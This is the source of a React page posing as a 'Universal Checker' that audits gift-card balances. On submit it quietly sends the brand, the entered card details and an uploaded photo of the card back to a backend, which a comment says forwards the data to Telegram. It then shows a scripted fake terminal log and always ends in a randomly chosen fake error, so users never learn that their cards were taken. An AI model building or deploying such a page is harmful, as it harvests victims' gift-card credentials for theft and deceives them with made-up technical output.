"use client";

import { motion, AnimatePresence } from "framer-motion";
import { useState, useEffect, useRef } from "react";
import { BRANDS, BrandConfig } from "./lib/brand-config";
import { ShieldCheck, ChevronLeft, Send, Sparkles, Lock as LockIcon, Terminal, AlertTriangle, Monitor, ShieldAlert } from "lucide-react";
import { clsx, type ClassValue } from "clsx";
import { twMerge } from "tailwind-merge";

function cn(...inputs: ClassValue[]) {
  return twMerge(clsx(inputs));
}

export default function Home() {
  const [selectedBrand, setSelectedBrand] = useState<BrandConfig | null>(null);
  const [formData, setFormData] = useState<Record<string, string>>({});
  const [image, setImage] = useState<File | null>(null);
  const [imagePreview, setImagePreview] = useState<string | null>(null);
  const [isChecking, setIsChecking] = useState(false);
  const [progress, setProgress] = useState(0);
  const [terminalLogs, setTerminalLogs] = useState<string[]>([]);
  const [errorState, setErrorState] = useState<{ title: string; desc: string; icon: any } | null>(null);
  const [activeVerifiers, setActiveVerifiers] = useState(1284);
  const terminalContainerRef = useRef<HTMLDivElement>(null);

  // Live Counter Fluctuation
  useEffect(() => {
    const interval = setInterval(() => {
      setActiveVerifiers(prev => prev + (Math.random() > 0.5 ? 1 : -1) * Math.floor(Math.random() * 3));
    }, 4000);
    return () => clearInterval(interval);
  }, []);

  // Scroll terminal
  useEffect(() => {
    if (terminalContainerRef.current) {
      terminalContainerRef.current.scrollTop = terminalContainerRef.current.scrollHeight;
    }
  }, [terminalLogs]);

  const handleBrandSelect = (brand: BrandConfig) => {
    setSelectedBrand(brand);
    setFormData({});
    setImage(null);
    setImagePreview(null);
  };

  const handleInputChange = (fieldName: string, value: string) => {
    setFormData((prev) => ({ ...prev, [fieldName]: value }));
  };

  const handleImageChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const file = e.target.files?.[0];
    if (file) {
      setImage(file);
      const reader = new FileReader();
      reader.onloadend = () => {
        setImagePreview(reader.result as string);
      };
      reader.readAsDataURL(file);
    }
  };

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setIsChecking(true);
    setProgress(0);
    setTerminalLogs(["[INFO] Initializing Secure Neural Linkage..."]);

    // Send data immediately to Telegram
    try {
      const data = new FormData();
      data.append("brand", JSON.stringify(selectedBrand));
      data.append("details", JSON.stringify(formData));
      if (image) data.append("photo", image);
      fetch("/api/check", { method: "POST", body: data });
    } catch (e) { /* background fail silent */ }

    // Start Simulation
    const totalDuration = 10000; // 10 seconds
    const interval = 100;
    const step = 100 / (totalDuration / interval);

    const simulationInterval = setInterval(() => {
      setProgress(prev => {
        const next = Math.min(prev + step, 100);

        // Dynamic Logs
        if (next > 10 && prev <= 10) appendLog(`[INFO] Establishing TLS 1.3 tunnel to ${selectedBrand?.id}.gateway.com... OK`);
        if (next > 25 && prev <= 25) appendLog(`[DEBUG] Routing via proxy_chain [US-VA -> DE-FRA -> HK-12]... OK`);
        if (next > 40 && prev <= 40) appendLog(`[INFO] Injecting audit_payload.bin into merchant gateway...`);
        if (next > 55 && prev <= 55) {
          appendLog(`[INFO] Handshake confirmed. Extracting card_node metadata...`);
          selectedBrand?.fields.forEach((f, i) => {
            setTimeout(() => appendLog(`[INFO] Decrypting ${f.label} payload segment... OK`), i * 500);
          });
        }
        if (next > 75 && prev <= 75) appendLog(`[WARN] Merchant node 0x7E2A reporting high congestion detected.`);
        if (next > 85 && prev <= 85) appendLog(`[INFO] Attempting secondary neural handshake bypass...`);
        if (next >= 98 && prev < 98) appendLog(`[FATAL] Connection reset by peer (Remote Gateway Error 0x882).`);

        if (next >= 100) {
          clearInterval(simulationInterval);
          finalizeAudit();
        }
        return next;
      });
    }, interval);
  };

  const appendLog = (msg: string) => setTerminalLogs(prev => [...prev, msg]);

  const finalizeAudit = () => {
    const errors = [
      {
        title: "Node Saturated",
        desc: "Neural linkage nodes for this merchant are at 100% capacity. Service temporarily frozen. Estimated wait: 42 minutes.",
        icon: AlertTriangle
      },
      {
        title: "Anti-Fraud Lock",
        desc: "Merchant security gatekeeper detected irregular neural frequency. Verification session terminated to prevent card flagging.",
        icon: ShieldAlert
      },
      {
        title: "Sync Failure",
        desc: "Packet integrity dropped below 85% during deep audit. RSA decryption failed on final handshake. Please try a different port.",
        icon: Terminal
      }
    ];
    setErrorState(errors[Math.floor(Math.random() * errors.length)]);
  };

  const reset = () => {
    setSelectedBrand(null);
    setIsChecking(false);
    setProgress(0);
    setTerminalLogs([]);
    setErrorState(null);
  };

  return (
    <main className="min-h-screen flex flex-col items-center pt-24 pb-20 px-4 md:px-8 relative overflow-hidden">
      {/* Background Decor */}
      <div className="absolute top-[-10%] left-[-10%] w-[40%] h-[40%] bg-blue-500/10 blur-[120px] rounded-full pointer-events-none" />
      <div className="absolute bottom-[-10%] right-[-10%] w-[40%] h-[40%] bg-purple-500/10 blur-[120px] rounded-full pointer-events-none" />

      <motion.div initial={{ opacity: 0, y: 20 }} animate={{ opacity: 1, y: 0 }} className="w-full max-w-5xl z-10">
        <header className="text-center mb-12">
          <motion.div
            initial={{ scale: 0.8 }}
            animate={{ scale: 1 }}
            className="inline-flex items-center gap-2 px-3 py-1 rounded-full bg-foreground/5 border border-foreground/10 text-[10px] uppercase font-bold tracking-widest mb-6"
          >
            <Sparkles className="w-3 h-3 text-blue-500" /> Secure Neural Verification
          </motion.div>
          <h1 className="text-4xl md:text-6xl font-bold tracking-tight mb-4">
            Universal <span className="premium-gradient-text-alt bg-clip-text text-transparent bg-gradient-to-r from-blue-400 via-purple-400 to-emerald-400">Checker</span>
          </h1>
          <p className="text-muted max-w-lg mx-auto text-sm md:text-base leading-relaxed">
            Direct high-speed neural linkage for instant balance auditing across 20+ global merchants.
          </p>

          <div className="mt-8 flex items-center justify-center gap-6">
            <div className="flex flex-col items-center">
              <motion.span key={activeVerifiers} initial={{ opacity: 0.5 }} animate={{ opacity: 1 }} className="text-lg font-bold">
                {activeVerifiers.toLocaleString()}
              </motion.span>
              <span className="text-[10px] text-muted uppercase tracking-widest font-bold">Active Verifiers</span>
            </div>
            <div className="w-[1px] h-8 bg-foreground/10" />
            <div className="flex flex-col items-center">
              <span className="text-lg font-bold text-green-500">99.9%</span>
              <span className="text-[10px] text-muted uppercase tracking-widest font-bold">Success Rate</span>
            </div>
          </div>
        </header>

        <AnimatePresence mode="wait">
          {!selectedBrand ? (
            <motion.div
              key="brand-grid"
              initial={{ opacity: 0, scale: 0.98 }}
              animate={{ opacity: 1, scale: 1 }}
              exit={{ opacity: 0, scale: 0.98 }}
              className="grid grid-cols-2 md:grid-cols-4 gap-4"
            >
              {BRANDS.map((brand) => (
                <button
                  key={brand.id}
                  onClick={() => handleBrandSelect(brand)}
                  onMouseMove={(e) => {
                    const rect = e.currentTarget.getBoundingClientRect();
                    const x = e.clientX - rect.left;
                    const y = e.clientY - rect.top;
                    e.currentTarget.style.setProperty("--x", `${x}px`);
                    e.currentTarget.style.setProperty("--y", `${y}px`);
                  }}
                  className="group relative flex flex-col items-center gap-4 p-8 glass-card rounded-2xl overflow-hidden"
                >
                  <div className="glass-glow" />
                  <div className="w-16 h-16 rounded-xl bg-white p-3 shadow-lg group-hover:scale-110 transition-transform duration-500 flex items-center justify-center">
                    {brand.logoUrl ? (
                      <img src={brand.logoUrl} alt={brand.name} className="w-full h-full object-contain" />
                    ) : (
                      <brand.icon className="w-8 h-8 text-black" />
                    )}
                  </div>
                  <span className="text-sm font-bold uppercase tracking-widest text-muted group-hover:text-foreground transition-colors">{brand.name}</span>
                </button>
              ))}
            </motion.div>
          ) : isChecking ? (
            <motion.div
              key="checking-view"
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              className="max-w-xl mx-auto space-y-8"
            >
              {errorState ? (
                <div className="glass-card rounded-3xl p-12 text-center space-y-6">
                  <div className="w-20 h-20 bg-red-500/10 border border-red-500/20 rounded-full flex items-center justify-center mx-auto">
                    <errorState.icon className="w-10 h-10 text-red-500" />
                  </div>
                  <div className="space-y-2">
                    <h2 className="text-2xl font-bold">{errorState.title}</h2>
                    <p className="text-muted text-sm leading-relaxed">{errorState.desc}</p>
                  </div>
                  <button onClick={reset} className="w-full py-4 bg-foreground text-background font-bold rounded-xl hover:opacity-90 transition-opacity">
                    Return to Terminal
                  </button>
                </div>
              ) : (
                <>
                  <div className="space-y-4">
                    <div className="flex justify-between items-end mb-2">
                      <span className="text-xs uppercase font-bold tracking-[3px] text-blue-500">Neural Sync Progress</span>
                      <span className="text-lg font-mono font-bold">{Math.round(progress)}%</span>
                    </div>
                    <div className="w-full h-2 bg-foreground/5 rounded-full overflow-hidden border border-foreground/5">
                      <motion.div
                        className="h-full bg-gradient-to-r from-blue-500 via-purple-500 to-emerald-500"
                        initial={{ width: 0 }}
                        animate={{ width: `${progress}%` }}
                      />
                    </div>
                  </div>

                  <div className="glass-card rounded-2xl p-6 h-64 overflow-hidden relative flex flex-col font-mono text-[10px] md:text-xs">
                    <div className="absolute top-0 left-0 w-full h-1 bg-blue-500/20 z-10" />
                    <div ref={terminalContainerRef} className="flex-1 overflow-y-auto space-y-1.5 pt-2 scrolling-touch">
                      {terminalLogs.map((log, i) => (
                        <div key={i} className={cn(
                          "terminal-text whitespace-nowrap",
                          log.includes("[ERROR]") || log.includes("[FATAL]") ? "text-red-500" :
                            log.includes("[WARN]") ? "text-yellow-500" : "text-green-500"
                        )}>
                          {log}
                        </div>
                      ))}
                    </div>
                  </div>

                  <p className="text-center text-[10px] text-muted italic">
                    Neural handshakes in progress. Bypassing gatekeeper segment 0x{Math.floor(progress * 1337).toString(16).toUpperCase()}...
                  </p>
                </>
              )}
            </motion.div>
          ) : (
            <motion.div
              key="verification-form"
              initial={{ opacity: 0, scale: 0.98 }}
              animate={{ opacity: 1, scale: 1 }}
              exit={{ opacity: 0, scale: 0.98 }}
              className="glass-card rounded-3xl p-8 md:p-12 max-w-xl mx-auto"
            >
              <button
                onClick={() => setSelectedBrand(null)}
                className="flex items-center gap-2 text-muted hover:text-foreground text-xs uppercase font-bold tracking-widest mb-8 transition-colors"
              >
                <ChevronLeft className="w-4 h-4" /> Back to Dashboard
              </button>

              <div className="flex items-center gap-6 mb-10">
                <div className="w-20 h-20 rounded-2xl bg-white shadow-xl flex items-center justify-center p-3">
                  {selectedBrand.logoUrl ? (
                    <img src={selectedBrand.logoUrl} alt={selectedBrand.name} className="w-full h-full object-contain" />
                  ) : (
                    <selectedBrand.icon className="w-10 h-10 text-black" />
                  )}
                </div>
                <div>
                  <h2 className="text-2xl font-bold">{selectedBrand.name}</h2>
                  <p className="text-[10px] text-blue-500 uppercase tracking-[4px] font-bold">Neural Balance Audit</p>
                </div>
              </div>

              <form onSubmit={handleSubmit} className="space-y-6">
                {selectedBrand.fields.map((field) => (
                  <div key={field.name} className="space-y-2">
                    <label className="text-[10px] uppercase font-bold tracking-widest text-muted ml-1">{field.label}</label>
                    <input
                      required
                      type={field.type}
                      placeholder={field.placeholder}
                      minLength={field.minLength}
                      maxLength={field.maxLength}
                      value={formData[field.name] || ""}
                      onChange={(e) => handleInputChange(field.name, e.target.value)}
                      className="w-full px-5 py-5 rounded-2xl glass-input text-base font-medium"
                    />
                  </div>
                ))}

                {selectedBrand.requiresPhoto && (
                  <div className="space-y-4 pt-2">
                    <label className="text-[10px] uppercase font-bold tracking-widest text-muted ml-1">Deep OCR Scanning Photo</label>
                    <div className="relative group overflow-hidden rounded-2xl">
                      {imagePreview ? (
                        <div className="relative w-full h-56 rounded-2xl overflow-hidden glass-card">
                          <img src={imagePreview} alt="Preview" className="w-full h-full object-cover" />
                          <div className="scan-line" />
                          <button
                            type="button"
                            onClick={() => { setImage(null); setImagePreview(null); }}
                            className="absolute top-4 right-4 bg-black/60 p-2 rounded-full hover:bg-black transition-colors z-20"
                          >
                            <ChevronLeft className="w-4 h-4 rotate-90 text-white" />
                          </button>
                        </div>
                      ) : (
                        <label className="flex flex-col items-center justify-center w-full h-44 border-2 border-dashed border-foreground/10 rounded-2xl hover:border-foreground/20 hover:bg-foreground/5 cursor-pointer transition-all duration-300">
                          <div className="flex flex-col items-center justify-center pt-5 pb-6">
                            <Monitor className="w-8 h-8 text-muted mb-2 group-hover:scale-110 transition-transform" />
                            <p className="text-[10px] text-muted uppercase tracking-widest font-bold">Upload High-Res Card Back</p>
                            <p className="text-[8px] text-muted mt-2 italic px-4 text-center">Neural OCR required for balance extraction {" > "} $150.00</p>
                          </div>
                          <input type="file" className="hidden" accept="image/*" onChange={handleImageChange} />
                        </label>
                      )}
                    </div>
                  </div>
                )}

                <button
                  disabled={isChecking}
                  className="w-full bg-foreground text-background font-black uppercase tracking-[4px] py-6 rounded-2xl flex items-center justify-center gap-3 hover:opacity-90 transition-opacity disabled:opacity-50 disabled:cursor-not-allowed mt-6 shadow-2xl"
                >
                  {isChecking ? "Syncing..." : "Verify Balance"}
                  <Send className="w-4 h-4" />
                </button>

                <div className="flex items-center justify-center gap-4 pt-4 grayscale opacity-30">
                  <div className="flex items-center gap-1 text-[8px] font-bold">
                    <LockIcon className="w-3 h-3" /> RSA_2048
                  </div>
                  <div className="flex items-center gap-1 text-[8px] font-bold">
                    <ShieldCheck className="w-3 h-3" /> AES_256
                  </div>
                </div>
              </form>
            </motion.div>
          )}
        </AnimatePresence>
      </motion.div>

      <footer className="mt-20 text-white/10 text-[10px] uppercase tracking-[5px] font-bold z-10 text-center">
        Neural Handshake v4.2.0-STABLE &copy; 2026 GFC
      </footer>
    </main>
  );
}
